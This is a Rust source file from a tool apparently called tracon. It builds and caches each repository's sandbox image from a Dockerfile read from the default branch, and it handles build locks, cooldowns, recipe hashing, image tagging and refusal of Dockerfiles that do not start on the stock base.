//! The image a repository's checks and preparation run in, built by the node
//! from the repository's own Dockerfile.
//!
//! The recipe is read from the repository's default branch through Git's
//! object store, never from a working tree: a candidate that could edit the
//! Dockerfile its own checks run in could make any check pass. What a recipe
//! produced is this node's state (`repo_image`), because a locally built image
//! has a different digest on every node; `[[repo]]` carries only the recipe.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex as StdMutex};
use std::time::Duration;

use sha2::{Digest, Sha256};
use tokio::sync::Mutex as AsyncMutex;

use crate::boundary::{
    Backend, BuildFailure, BuiltImage, ImageBuild, ImageBuilder, ImageStore, Presence, StepsBuilder,
};
use crate::config::{Config, Repo};
use crate::runner::{Runner, RunnerCommand};
use crate::store::{RepoImageStart, Store};

/// The image checks and preparation run in.
pub const BASE: &str = "base";

/// An image built for `repo_setup_try` from a drafted entry's Dockerfile.
/// Never what a repository's checks or sessions run in: an entry with the
/// same recipe adopts it as its `BASE` instead of building it again.
pub const TRIAL: &str = "trial";

/// Bumped when `normalised` changes what it adds, so every repository's image
/// is rebuilt with the new layer.
const NORMALISER: &str = "1";

const RECIPE_LABEL: &str = "io.tracon.recipe";

/// Long enough for a cold build of a full dev environment, short enough that a
/// build waiting on a prompt it will never get does not hold a session's start
/// for ever.
pub(crate) const BUILD_TIMEOUT: Duration = Duration::from_secs(45 * 60);

/// What a repository's image is built from, at one commit of its default
/// branch.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Recipe {
    pub dockerfile: String,
    /// The context directory inside the repository; empty for its root.
    pub context: String,
    pub source_ref: String,
    pub source_commit: String,
    /// The context directory as a Git tree: what the build is given.
    pub context_tree: String,
    /// The Dockerfile, its context and the node's own layer, as one hash. A
    /// commit that touches none of them leaves it — and the image — as it was.
    pub hash: String,
    /// `[[repo]] build`: root steps on the stock base, built in place of a
    /// Dockerfile (`dockerfile` and `context` are then empty).
    pub steps: Vec<String>,
    /// The pinned stock base `steps` are built on.
    pub steps_base: String,
    /// The hosts `steps` reach, the entry's `egress` expanded.
    pub steps_egress: Vec<String>,
    /// The node's tools image (`crate::tools_image`) the image is built on,
    /// in place of the stock base; empty with no `[sandbox] build`.
    pub tools_image: String,
}

/// What `ensure_base` found or made.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Ensured {
    /// The repository's entry names no Dockerfile: nothing here to build.
    Unconfigured,
    /// The image for the current recipe was already built.
    Current(String),
    Rebuilt(String),
    /// The current recipe could not be built; an earlier image still stands.
    Stale {
        using: String,
        error: String,
    },
    /// There is no image for this repository at all.
    Unavailable {
        reason: String,
    },
}

impl Ensured {
    pub fn image(&self) -> Option<&str> {
        match self {
            Ensured::Current(image) | Ensured::Rebuilt(image) => Some(image),
            Ensured::Stale { using, .. } => Some(using),
            Ensured::Unconfigured | Ensured::Unavailable { .. } => None,
        }
    }
}

/// Why `repo`'s image was last not built, when no build row says so: the
/// builder was unavailable or cooling down, the entry was refused or held,
/// or a build the builder failed was dropped rather than recorded. Without
/// it, a `tracon repo build` that built nothing has nothing to read back.
/// Kept in memory: what a restart forgets, the next attempt says again.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct Unbuilt {
    pub repo_path: String,
    pub reason: String,
    /// The earlier image runs still use, if one stands.
    pub using: Option<String>,
    pub at_ms: i64,
}

#[derive(Default)]
struct Attempts {
    /// The last attempt for each repository that built nothing a row shows.
    unbuilt: HashMap<PathBuf, Unbuilt>,
    /// How many `ensure_base` calls are under way for each repository,
    /// waiting for the build lock included.
    ensuring: HashMap<PathBuf, usize>,
}

fn attempts() -> &'static StdMutex<Attempts> {
    static ATTEMPTS: std::sync::LazyLock<StdMutex<Attempts>> =
        std::sync::LazyLock::new(Default::default);
    &ATTEMPTS
}

/// Every repository whose last attempt built nothing a row shows, and why.
pub fn unbuilt() -> Vec<Unbuilt> {
    let mut notes: Vec<Unbuilt> = attempts()
        .lock()
        .unwrap()
        .unbuilt
        .values()
        .cloned()
        .collect();
    notes.sort_by(|a, b| a.repo_path.cmp(&b.repo_path));
    notes
}

/// The repositories an `ensure_base` is under way for: one asked for now
/// may be waiting behind another build before its own row appears.
pub fn ensuring() -> Vec<String> {
    let mut paths: Vec<String> = attempts()
        .lock()
        .unwrap()
        .ensuring
        .keys()
        .map(|path| path.to_string_lossy().into_owned())
        .collect();
    paths.sort();
    paths
}

/// Counts an `ensure_base` under way for `repo` until dropped.
struct Ensuring(PathBuf);

impl Ensuring {
    fn start(repo: &Path) -> Self {
        *attempts()
            .lock()
            .unwrap()
            .ensuring
            .entry(repo.to_path_buf())
            .or_default() += 1;
        Ensuring(repo.to_path_buf())
    }
}

impl Drop for Ensuring {
    fn drop(&mut self) {
        let mut attempts = attempts().lock().unwrap();
        if let Some(count) = attempts.ensuring.get_mut(&self.0) {
            *count -= 1;
            if *count == 0 {
                attempts.ensuring.remove(&self.0);
            }
        }
    }
}

/// Say what an `ensure_base` that began at `begun_ms` came to. One that
/// leaves `repo` without its current image is logged, and noted for `repo
/// ls` and Settings unless a failed build row already says it.
fn settle_outcome(store: &Store, repo: &Path, begun_ms: i64, ensured: &Ensured) {
    let (reason, using) = match ensured {
        Ensured::Stale { using, error } => (error, Some(using.clone())),
        Ensured::Unavailable { reason } => (reason, None),
        Ensured::Unconfigured | Ensured::Current(_) | Ensured::Rebuilt(_) => {
            attempts().lock().unwrap().unbuilt.remove(repo);
            return;
        }
    };
    let latest = store
        .latest_repo_image(&repo.to_string_lossy(), BASE)
        .ok()
        .flatten()
        .filter(|row| {
            row.status == "failed" && !row.error.is_empty() && reason.contains(&row.error)
        });
    if let Some(row) = latest {
        // A recorded failure shows itself; one that finished during this
        // call was logged as it failed.
        attempts().lock().unwrap().unbuilt.remove(repo);
        if row.finished_ms.unwrap_or(0) < begun_ms {
            tracing::warn!(repo = %repo.display(), %reason, "repository image not built");
        }
        return;
    }
    match &using {
        Some(image) => {
            tracing::warn!(repo = %repo.display(), %reason, using = %image, "repository image not built; the earlier image stands")
        }
        None => tracing::warn!(repo = %repo.display(), %reason, "repository image not built"),
    }
    attempts().lock().unwrap().unbuilt.insert(
        repo.to_path_buf(),
        Unbuilt {
            repo_path: repo.to_string_lossy().into_owned(),
            reason: reason.clone(),
            using,
            at_ms: crate::store::now_ms(),
        },
    );
}

/// One build at a time per repository: two sessions starting together wait
/// for one image rather than building it twice.
fn build_lock(repo: &Path) -> Arc<AsyncMutex<()>> {
    static LOCKS: std::sync::LazyLock<StdMutex<HashMap<PathBuf, Arc<AsyncMutex<()>>>>> =
        std::sync::LazyLock::new(|| StdMutex::new(HashMap::new()));
    LOCKS
        .lock()
        .unwrap()
        .entry(repo.to_path_buf())
        .or_default()
        .clone()
}

/// The last build each repository's lock saw finish: a count of the builds
/// finished so far, the recipe it built, and what came of it. A request that
/// waited on the lock while a build of its own recipe ran takes that build's
/// outcome rather than building the same recipe a second time.
type Finished = HashMap<PathBuf, (u64, String, Ensured)>;

fn finished() -> &'static StdMutex<Finished> {
    static FINISHED: std::sync::LazyLock<StdMutex<Finished>> =
        std::sync::LazyLock::new(Default::default);
    &FINISHED
}

/// How many builds of `repo` have finished, for telling later which one
/// finished while a request waited.
fn finished_count(repo: &Path) -> u64 {
    finished()
        .lock()
        .unwrap()
        .get(repo)
        .map_or(0, |(count, _, _)| *count)
}

fn record_finished(repo: &Path, recipe_hash: &str, ensured: &Ensured) {
    let mut finished = finished().lock().unwrap();
    let count = finished.get(repo).map_or(0, |(count, _, _)| *count) + 1;
    finished.insert(
        repo.to_path_buf(),
        (count, recipe_hash.to_string(), ensured.clone()),
    );
}

/// The outcome of a build of `recipe_hash` that finished after `seen`, as a
/// request that waited for it takes it. Its image is `Current` to that
/// request: the build that made it is the one that warms its cache.
fn joined(repo: &Path, recipe_hash: &str, seen: u64) -> Option<Ensured> {
    let finished = finished().lock().unwrap();
    let (count, hash, ensured) = finished.get(repo)?;
    if *count == seen || hash != recipe_hash {
        return None;
    }
    Some(match ensured.clone() {
        Ensured::Rebuilt(image) => Ensured::Current(image),
        other => other,
    })
}

/// One base-cache warm-up at a time per repository.
fn warm_lock(repo: &Path) -> Arc<AsyncMutex<()>> {
    static LOCKS: std::sync::LazyLock<StdMutex<HashMap<PathBuf, Arc<AsyncMutex<()>>>>> =
        std::sync::LazyLock::new(|| StdMutex::new(HashMap::new()));
    LOCKS
        .lock()
        .unwrap()
        .entry(repo.to_path_buf())
        .or_default()
        .clone()
}

/// When the build of `recipe_hash` now running for `repo` started, if one
/// is, its warm-up included: a forced build asked for meanwhile joins it
/// rather than starting another, and whoever asked follows that one.
pub fn in_flight(store: &Store, repo: &Path, recipe_hash: &str) -> Option<i64> {
    if build_lock(repo).try_lock().is_ok() {
        return None;
    }
    let settling = settling().lock().unwrap().get(repo).map(String::as_str) == Some(recipe_hash);
    store
        .latest_repo_image(&repo.to_string_lossy(), BASE)
        .ok()
        .flatten()
        .filter(|row| row.recipe_hash == recipe_hash)
        .filter(|row| row.status == "building" || (settling && row.status == "ready"))
        .map(|row| row.started_ms)
}

/// The recipe each repository's just-built image is being warmed for, under
/// the build lock.
fn settling() -> &'static StdMutex<HashMap<PathBuf, String>> {
    static SETTLING: std::sync::LazyLock<StdMutex<HashMap<PathBuf, String>>> =
        std::sync::LazyLock::new(Default::default);
    &SETTLING
}

/// Marks `repo`'s build as warming until dropped, however the warm-up ends.
struct Settling<'a>(&'a Path);

impl<'a> Settling<'a> {
    fn start(repo: &'a Path, recipe_hash: &str) -> Self {
        settling()
            .lock()
            .unwrap()
            .insert(repo.to_path_buf(), recipe_hash.to_string());
        Self(repo)
    }
}

impl Drop for Settling<'_> {
    fn drop(&mut self) {
        settling().lock().unwrap().remove(self.0);
    }
}

/// How long a builder that could not build is left alone for one recipe.
/// Every check run and preparation queued behind an outage would otherwise
/// each stage a tree and run the builder's check again, minutes of work to
/// learn the same thing.
const COOLDOWN: Duration = Duration::from_secs(120);

type Cooldowns = HashMap<(PathBuf, String), (std::time::Instant, String)>;

/// Builder outages still cooling down, by repository and recipe: until when,
/// and what the builder said.
fn cooldowns() -> &'static StdMutex<Cooldowns> {
    static COOLDOWNS: std::sync::LazyLock<StdMutex<Cooldowns>> =
        std::sync::LazyLock::new(Default::default);
    &COOLDOWNS
}

fn retry_note(error: &str, until: std::time::Instant) -> String {
    let left = until
        .saturating_duration_since(std::time::Instant::now())
        .as_secs()
        .max(1);
    format!("{error}; tried again in {left}s, or at once by `tracon repo build`")
}

/// What a builder outage left for this recipe, while it cools down.
fn cooling(repo: &Path, key: &str) -> Option<String> {
    let mut cooldowns = cooldowns().lock().unwrap();
    let at = (repo.to_path_buf(), key.to_string());
    match cooldowns.get(&at) {
        Some((until, error)) if *until > std::time::Instant::now() => {
            Some(retry_note(error, *until))
        }
        Some(_) => {
            cooldowns.remove(&at);
            None
        }
        None => None,
    }
}

/// Leave this recipe alone for a while after the builder could not build
/// it; the error, saying when it is tried again.
fn cool(repo: &Path, key: &str, error: &str) -> String {
    let until = std::time::Instant::now() + COOLDOWN;
    cooldowns().lock().unwrap().insert(
        (repo.to_path_buf(), key.to_string()),
        (until, error.to_string()),
    );
    retry_note(error, until)
}

fn warm(repo: &Path, key: &str) {
    cooldowns()
        .lock()
        .unwrap()
        .remove(&(repo.to_path_buf(), key.to_string()));
}

/// The `[[repo]]` entry for `repo`, if it names a Dockerfile or build steps
/// to build.
pub fn building_entry(cfg: &Config, repo: &Path) -> Option<Repo> {
    cfg.repos()
        .iter()
        .find(|entry| entry.matches(repo))
        .filter(|entry| entry.dockerfile.is_some() || !entry.build.is_empty())
        .cloned()
}

/// The recipe `entry` names, as the repository's default branch has it now,
/// on what the node builds repository images on now: its tools image where
/// `[sandbox] build` makes one (`Err` while that is not built), else the
/// pinned stock base.
pub async fn recipe(
    cfg: &Config,
    repo: &Path,
    entry: &Repo,
    run_as: &RunAs,
) -> Result<Recipe, String> {
    let tools = crate::tools_image::current(cfg)?;
    let base = tools.clone().or_else(crate::sandbox_images::active_base);
    if !entry.build.is_empty() {
        let base = base.ok_or(STEPS_UNPINNED)?;
        let mut recipe = steps_recipe(repo, entry, &base).await?;
        recipe.tools_image = tools.unwrap_or_default();
        return Ok(recipe);
    }
    let dockerfile = entry
        .dockerfile
        .clone()
        .ok_or("the repository's entry names no dockerfile")?;
    let context = match entry.context.as_deref() {
        Some(".") => String::new(),
        Some(context) => context.to_string(),
        None => dockerfile
            .rsplit_once('/')
            .map(|(directory, _)| directory.to_string())
            .unwrap_or_default(),
    };
    let dir = repo.to_string_lossy();
    let (source_ref, source_commit) = managed_default_commit(repo).await?;
    let found = |what: &str, path: &str| {
        format!(
            "{what} {path} is not in {source_ref} ({})",
            &source_commit[..source_commit.len().min(12)]
        )
    };
    let blob = crate::review::resolve(&dir, &format!("{source_commit}:{dockerfile}"))
        .await
        .map_err(|_| found("the Dockerfile", &dockerfile))?;
    // `<commit>:<path>` takes everything after the colon as the path, so the
    // root, which has no path, is asked for by peeling the commit instead.
    let tree = match context.is_empty() {
        true => format!("{source_commit}^{{tree}}"),
        false => format!("{source_commit}:{context}"),
    };
    let context_tree = crate::review::resolve(&dir, &tree)
        .await
        .map_err(|_| found("the build context", &context))?;
    let mut hash = Sha256::new();
    for part in [NORMALISER, &dockerfile, &blob, &context, &context_tree] {
        hash.update(part.as_bytes());
        hash.update([0]);
    }
    hash.update(run_as.key().as_bytes());
    hash.update([0]);
    // A recipe may stand on the stock base (`FROM ${TRACON_SANDBOX_BASE}`),
    // or the node's tools image in its place, so a new one is a new recipe.
    if let Some(base) = &base {
        hash.update(crate::sandbox_images::BASE_ARG.as_bytes());
        hash.update([0]);
        hash.update(base.as_bytes());
        hash.update([0]);
    }
    Ok(Recipe {
        dockerfile,
        context,
        source_ref,
        source_commit,
        context_tree,
        hash: hex::encode(hash.finalize()),
        steps: Vec::new(),
        steps_base: String::new(),
        steps_egress: Vec::new(),
        tools_image: tools.unwrap_or_default(),
    })
}

/// The commit the recipe is read at. A clone the node manages always has
/// `origin/HEAD`; an operator's own checkout made with `git init` may not, and
/// what it has committed is then the only default there is. Never the working
/// tree, in either case.
pub(crate) async fn default_commit(repo: &Path) -> Result<(String, String), String> {
    let dir = repo.to_string_lossy();
    if let Ok(commit) = crate::review::resolve(&dir, "refs/remotes/origin/HEAD^{commit}").await {
        let name = match crate::review::default_base(&dir).await {
            Ok(branch) => format!("origin/{branch}"),
            Err(_) => "origin/HEAD".into(),
        };
        return Ok((name, commit));
    }
    if repo.starts_with(crate::forge::managed_root(&Config::state_dir())) {
        return Err(no_origin_head(repo).await);
    }
    crate::review::resolve(&dir, "HEAD^{commit}")
        .await
        .map(|commit| ("HEAD".to_string(), commit))
        .map_err(|_| {
            format!(
                "{} has no commit to read the Dockerfile from",
                repo.display()
            )
        })
}

/// Why a managed clone's `origin/HEAD` gives no commit to read: missing,
/// naming a branch that is not there, or a plain ref rather than the
/// symbolic one Git makes, with the clone's path and what Git said.
async fn no_origin_head(repo: &Path) -> String {
    let dir = repo.to_string_lossy();
    let at = repo.display();
    const REPAIR: &str = "a fetch for a build or a session runs `git remote set-head origin \
         --auto` to repair it";
    match crate::review::symbolic_ref(&dir, "refs/remotes/origin/HEAD").await {
        Ok(target) => {
            let said = crate::review::verify(&dir, &format!("{target}^{{commit}}"))
                .await
                .err()
                .map(|error| error.to_string())
                .unwrap_or_default();
            format!(
                "the clone at {at} has an origin/HEAD naming {target}, which is not there \
                 (dangling), so there is no default branch to read the Dockerfile from; \
                 {REPAIR}: {said}"
            )
        }
        Err(symbolic) => match crate::review::verify(&dir, "refs/remotes/origin/HEAD").await {
            Ok(object) => format!(
                "the clone at {at} has an origin/HEAD that is not a symbolic ref but a plain \
                 one, to {object}, which is not a commit; {REPAIR}: {symbolic}"
            ),
            Err(missing) => format!(
                "the clone at {at} has no origin/HEAD to read the Dockerfile from; {REPAIR}: \
                 {missing}"
            ),
        },
    }
}

/// How long a managed clone that could not be made is left before the next
/// read tries again: a snapshot is looked for on every check, and a clone
/// asked of an unreachable forge on each would hold every one up.
const CLONE_RETRY: std::time::Duration = std::time::Duration::from_secs(10 * 60);

/// The managed clones that could not be made lately, with when and why.
fn unmade() -> &'static std::sync::Mutex<HashMap<PathBuf, (std::time::Instant, String)>> {
    static UNMADE: std::sync::OnceLock<
        std::sync::Mutex<HashMap<PathBuf, (std::time::Instant, String)>>,
    > = std::sync::OnceLock::new();
    UNMADE.get_or_init(Default::default)
}

/// [`default_commit`] for a repository read to build or snapshot: a managed
/// clone not on disk yet is made first, from its forge with the node's
/// credential or anonymously, as `tracon repo build` makes one. One that
/// could not be made is said once in the log, and not tried again for
/// [`CLONE_RETRY`]: until then each read is refused with the same error.
pub(crate) async fn managed_default_commit(repo: &Path) -> Result<(String, String), String> {
    let root = crate::forge::managed_root(&Config::state_dir());
    if let Ok(rest) = repo.strip_prefix(&root) {
        if !repo.join(".git").exists() {
            make_managed_clone(repo, rest).await?;
        }
    }
    default_commit(repo).await
}

async fn make_managed_clone(repo: &Path, under_root: &Path) -> Result<(), String> {
    let identity = under_root
        .components()
        .map(|part| part.as_os_str().to_string_lossy())
        .collect::<Vec<_>>()
        .join("/");
    if let Some((since, error)) = unmade().lock().unwrap().get(repo).cloned() {
        if since.elapsed() < CLONE_RETRY {
            return Err(error);
        }
    }
    let (broker, node_id) = crate::broker::node_broker()
        .unwrap_or_else(|| (crate::broker::Broker::default().shared(), String::new()));
    match crate::forge::ensure_clone_for_build(&broker, &node_id, &identity).await {
        Ok(_) => {
            unmade().lock().unwrap().remove(repo);
            tracing::info!(repo = %repo.display(), %identity, "made the managed clone to read its default branch");
            Ok(())
        }
        Err(error) => {
            let error = format!(
                "{identity} could not be cloned to {}: {error}",
                repo.display()
            );
            let mut unmade = unmade().lock().unwrap();
            let said = unmade.get(repo).is_some_and(|(_, said)| *said == error);
            if !said {
                tracing::warn!(repo = %repo.display(), %error, "no managed clone to read the default branch from");
            }
            unmade.insert(
                repo.to_path_buf(),
                (std::time::Instant::now(), error.clone()),
            );
            Err(error)
        }
    }
}

/// Fetch a managed clone before its default branch is read for a warm-up,
/// as `tracon repo build` fetches it, which also repairs its `origin/HEAD`
/// (`forge::refresh_for_build`). Best effort: a fetch that fails leaves the
/// default branch it fetched last, and says so in the log.
pub(crate) async fn refresh_managed(repo: &Path) {
    let root = crate::forge::managed_root(&Config::state_dir());
    if !repo.starts_with(&root) || !repo.join(".git").exists() {
        return;
    }
    let (broker, node_id) = crate::broker::node_broker()
        .unwrap_or_else(|| (crate::broker::Broker::default().shared(), String::new()));
    if let Err(error) = crate::forge::refresh_for_build(&broker, repo, &node_id).await {
        tracing::warn!(repo = %repo.display(), %error, "the managed clone could not be fetched before its warm-up; reading what it fetched last");
    }
}

/// `localhost/tracon-repo-<name>-<hash>`: readable in `podman images`, and
/// distinct for two repositories that share a directory name. A node with a
/// `[boundary] resource_prefix` of its own names them `<prefix>-repo-…`, so
/// a second node on one store never moves the first's tags; the default
/// prefix keeps the name every image was built under. Each build is tagged
/// under it with a tag of its own ([`build_tag`]).
pub(crate) fn image_name(repo: &Path) -> String {
    let slug: String = repo
        .file_name()
        .map(|name| name.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
        .collect();
    let slug = slug.trim_matches('-');
    let hash = hex::encode(Sha256::digest(repo.as_os_str().as_encoded_bytes()));
    let stem = image_stem();
    match slug.is_empty() {
        true => format!("{stem}{}", &hash[..10]),
        false => format!("{stem}{slug}-{}", &hash[..10]),
    }
}

/// What every repository image of this node's is named under:
/// `localhost/<prefix>-repo-`.
pub(crate) fn image_stem() -> String {
    format!("localhost/{}", crate::config::resource_name("repo-"))
}

/// The tag one build is made under: `<name>:<key>-<build>`, the first
/// characters of its recipe (or layer key) and the store row that records
/// it. No other build shares it, so nothing another process builds (a
/// second node on the same image store, a test on the same checkout path)
/// can move it between the build and the digest read back from it, or take
/// the last name the recorded `name@sha256:…` resolves by off the image
/// while something still runs from it: Podman resolves a digest reference
/// only through a tag of the same name.
pub(crate) fn build_tag(name: &str, key: &str, build: &str) -> String {
    let build: String = build.chars().filter(char::is_ascii_alphanumeric).collect();
    format!("{name}:{}-{build}", &key[..key.len().min(12)])
}

/// A build's labels: its recipe, and this node as its owner
/// (`crate::image_gc`).
pub(crate) fn build_labels(recipe_hash: &str) -> Vec<(String, String)> {
    crate::image_gc::with_owner(&[(RECIPE_LABEL.to_string(), recipe_hash.to_string())])
}

/// Who a run in a repository's image is, which decides what the node's layer
/// over it does: this uid and group, never root, with this home. Part of
/// every key built from it, so an image made for one profile is never taken
/// for another's.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RunAs {
    pub uid: i64,
    pub home: String,
}

impl RunAs {
    /// The profile every runtime runs repository images with: the stock
    /// base's own user, which every sandbox runs as.
    pub fn sandbox() -> Self {
        RunAs {
            uid: 65532,
            home: crate::sandbox_images::HOME.into(),
        }
    }

    /// What a key adds for this profile.
    fn key(&self) -> String {
        format!("pod:{}:{}", self.uid, self.home)
    }
}

/// The node's layer over a repository's own image, so every run in it meets
/// the same thing whatever the Dockerfile ended on.
///
/// An `ENTRYPOINT` (a devcontainer's process supervisor) would swallow the
/// command a run names, and a login shell on some bases resets `PATH`,
/// losing what the Dockerfile's `ENV PATH` added; the profile line puts it
/// back.
///
/// A run is never root: it runs as the profile's uid, which owns `/work`,
/// `/cache` and the harness's home here, and the image says so with its last
/// `USER`. The uid is given a name where the image has none for it, because
/// Git, SSH and some package managers refuse to run as a uid with no passwd
/// entry. What the repository installed has to be readable and executable
/// by that uid, which nothing here can arrange after the fact (see
/// ARCHITECTURE, "the recipe is configuration").
fn normalised(source: &str, run_as: &RunAs) -> String {
    let RunAs { uid, home } = run_as;
    format!(
        "FROM {source}\n\
         USER 0:0\n\
         RUN mkdir -p /work /cache {home} && chown {uid}:{uid} /work /cache \
         && chown -R {uid}:{uid} {home} \
         && if ! grep -q '^[^:]*:[^:]*:{uid}:' /etc/passwd 2>/dev/null; then \
         echo 'harness:x:{uid}:{uid}::{home}:/bin/sh' >> /etc/passwd; fi \
         && if ! grep -q '^[^:]*:[^:]*:{uid}:' /etc/group 2>/dev/null; then \
         echo 'harness:x:{uid}:' >> /etc/group; fi \
         && if [ -d /etc/profile.d ]; then \
         printf 'export PATH=\"%s\"\\n' \"$PATH\" > /etc/profile.d/zz-tracon-path.sh; fi\n\
         ENV HOME={home}\n\
         WORKDIR /work\n\
         USER {uid}:{uid}\n\
         ENTRYPOINT []\n"
    )
}

/// Why `entry` is refused, if it is: it names an `image`, or a Dockerfile
/// (whose text is `dockerfile`, where it could be read) that does not begin
/// on the stock base. Every sandbox runs as the base's own user, in the
/// `/work`, `/cache` and home the base made that user's; an image of the
/// repository's own has none of them, and no layer over an arbitrary image
/// can be trusted to add them.
pub fn off_the_stock_base(entry: &Repo, dockerfile: Option<&str>) -> Option<String> {
    let path = entry.path.display();
    let migrate = "this node's sandboxes run every repository on the stock base; install what \
        it needs with root `build` steps in its [[repo]] entry, and fetch its dependencies with \
        `prepare`";
    if let Some(image) = &entry.image {
        return Some(format!(
            "[[repo]] {path}: `image = {image:?}` is refused: {migrate}"
        ));
    }
    let named = entry.dockerfile.as_deref()?;
    let from = first_from(dockerfile?)?;
    let base = crate::sandbox_images::BASE_ARG;
    if from == format!("${{{base}}}") || from == format!("${base}") {
        return None;
    }
    Some(format!(
        "[[repo]] {path}: `dockerfile = {named:?}` begins `FROM {from}`, not \
         `FROM ${{{base}}}`, and is refused: {migrate} (or begin the Dockerfile \
         `FROM ${{{base}}}`)"
    ))
}

/// [`off_the_stock_base`] for `repo`, reading its Dockerfile from the default
/// branch as a build would. One that cannot be read is left to the build to
/// report.
pub async fn refusal(repo: &Path, entry: &Repo) -> Option<String> {
    let dockerfile = match &entry.dockerfile {
        Some(path) if entry.image.is_none() => {
            let (_, commit) = default_commit(repo).await.ok()?;
            let object = format!("{commit}:{path}");
            let blob = crate::review::blob(&repo.to_string_lossy(), &object)
                .await
                .ok()?;
            Some(String::from_utf8_lossy(&blob).into_owned())
        }
        _ => None,
    };
    off_the_stock_base(entry, dockerfile.as_deref())
}

/// What a Dockerfile's first `FROM` stands on, its flags and stage name
/// aside.
fn first_from(dockerfile: &str) -> Option<String> {
    let mut instruction = String::new();
    for line in dockerfile.lines() {
        let line = line.trim();
        // Comments are dropped inside a continued instruction too.
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(continued) = line.strip_suffix('\\') {
            instruction.push_str(continued);
            instruction.push(' ');
            continue;
        }
        instruction.push_str(line);
        let mut words = instruction.split_whitespace();
        if words
            .next()
            .is_some_and(|word| word.eq_ignore_ascii_case("FROM"))
        {
            return words
                .find(|word| !word.starts_with("--"))
                .map(str::to_string);
        }
        instruction.clear();
    }
    None
}

/// The image one session's harness runs in. Kept with a sandbox the node
/// leaves running (`runner::reattach`), so the session carried on in it says
/// what it runs in rather than what would be chosen now.
#[derive(Debug, Clone, Default, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct SessionImage {
    /// `None` is the stock base.
    pub image: Option<String>,
    /// The repository image under it: what its checks run in.
    pub toolchain_image: Option<String>,
    /// Why a session whose repository has an image is not running in it.
    pub note: Option<String>,
}

/// `image_source` for a session from the bundle on the release's own base.
pub const STOCK_BASE: &str = "stock base";

/// `image_source` for a session in its repository's own image: the one its
/// entry names or builds.
pub const REPOSITORY_IMAGE: &str = "repository image";

impl SessionImage {
    /// The one `image_source` a session reports. With the harness from the
    /// bundle there is no harness image: a session with no image of its own
    /// runs on the stock base, and one in an image other than its toolchain
    /// runs from the snapshot prepared in that toolchain.
    ///
    /// With `[sandbox] build`, the node's own image is its tools image
    /// (`crate::tools_image::SOURCE`) in place of the stock base.
    pub fn source(&self, cfg: &Config) -> &'static str {
        let tools = crate::tools_image::current(cfg).ok().flatten();
        match (&self.image, &self.toolchain_image) {
            (None, _) if tools.is_some() => crate::tools_image::SOURCE,
            (None, _) => STOCK_BASE,
            (Some(image), Some(toolchain)) if image != toolchain => {
                crate::sandbox_images::SNAPSHOT_SOURCE
            }
            (Some(image), _) if *image == crate::sandbox_images::base_image(cfg) => STOCK_BASE,
            (Some(image), _) if Some(image) == tools.as_ref() => crate::tools_image::SOURCE,
            (Some(_), _) => REPOSITORY_IMAGE,
        }
    }

    pub fn from_snapshot(&self, cfg: &Config) -> bool {
        self.source(cfg) == crate::sandbox_images::SNAPSHOT_SOURCE
    }

    /// The image a session reports it runs in: the node's own
    /// (`environment::harness_image`), where a session from the bundle has
    /// none of its own.
    pub fn reported(&self, cfg: &Config) -> String {
        self.image
            .clone()
            .unwrap_or_else(|| crate::environment::harness_image(cfg))
    }

    fn aside(note: impl Into<String>) -> Self {
        Self {
            note: Some(note.into()),
            ..Default::default()
        }
    }
}

/// The image a session on `repo` runs in. Nothing is layered over it: the
/// harness comes from the bundle. The repository's prepared snapshot where
/// its entry prepares anything (made now, once, if there is none for what
/// the default branch needs), else its own image, else the stock base.
///
/// A repository with no image yet builds one here, and `building` is called
/// first because that takes minutes. One whose Dockerfile has since moved
/// starts on the image it has and is rebuilt behind the session, so a
/// Dockerfile change costs the next session nothing and this one no wait.
/// Anything that stops the session having its repository's image leaves it
/// on the stock base, with the reason: a session that cannot build is still
/// the one that can fix what broke. `Err` is a repository this node refuses
/// ([`refusal`]), whose session does not start.
pub async fn session_image(
    backend: &Arc<dyn Backend>,
    cfg: &Arc<Config>,
    store: &Arc<Store>,
    repo: &Path,
    building: &(dyn Fn() + Send + Sync),
) -> Result<SessionImage, String> {
    let repos = cfg.repos();
    let Some(entry) = repos.iter().find(|entry| entry.matches(repo)) else {
        return Ok(SessionImage::default());
    };
    if let Some(refused) = refusal(repo, entry).await {
        return Err(refused);
    }
    let toolchain = match (&entry.image, &entry.dockerfile, backend.image_store()) {
        (None, None, _) if entry.build.is_empty() => crate::environment::harness_image(cfg),
        (_, _, Some(images)) => {
            match repository_base(backend, cfg, store, repo, entry, images, building).await {
                Ok(base) => base,
                Err(aside) => return Ok(aside),
            }
        }
        (_, _, None) => {
            return Ok(SessionImage::aside(format!(
                "the {} runtime cannot build images",
                backend.kind()
            )))
        }
    };
    let environment = crate::environment::environment_for(cfg, store, Some(repo));
    let snapshot = match environment.image == toolchain {
        true => {
            crate::sandbox_images::snapshot_for(
                backend.as_ref(),
                cfg,
                store,
                repo,
                &environment,
                true,
            )
            .await
        }
        // A standing image is what this session runs; the one its checks
        // will run is still being built.
        false => None,
    };
    Ok(SessionImage {
        image: Some(snapshot.unwrap_or_else(|| toolchain.clone())),
        toolchain_image: Some(toolchain),
        note: None,
    })
}

/// The repository's own image a session on `repo` stands on: the one its
/// entry names, or the one built from its Dockerfile (built here if there is
/// none yet, rebuilt behind the session if its recipe moved). `Err` is what
/// the session is told instead.
async fn repository_base(
    backend: &Arc<dyn Backend>,
    cfg: &Arc<Config>,
    store: &Arc<Store>,
    repo: &Path,
    entry: &Repo,
    images: &dyn ImageStore,
    building: &(dyn Fn() + Send + Sync),
) -> Result<String, SessionImage> {
    Ok(match &entry.image {
        Some(image) => image.clone(),
        None => {
            let repo_path = repo.to_string_lossy();
            // A registry that cannot be asked keeps what is standing.
            let standing = match store.ready_repo_image(&repo_path, BASE).ok().flatten() {
                Some(row) if images.presence(&row.image).await != Presence::Absent => Some(row),
                _ => None,
            };
            match standing {
                Some(row) => {
                    let moved = recipe(cfg, repo, entry, &RunAs::sandbox())
                        .await
                        .is_ok_and(|recipe| recipe.hash != row.recipe_hash);
                    if moved {
                        let (backend, cfg, store) = (backend.clone(), cfg.clone(), store.clone());
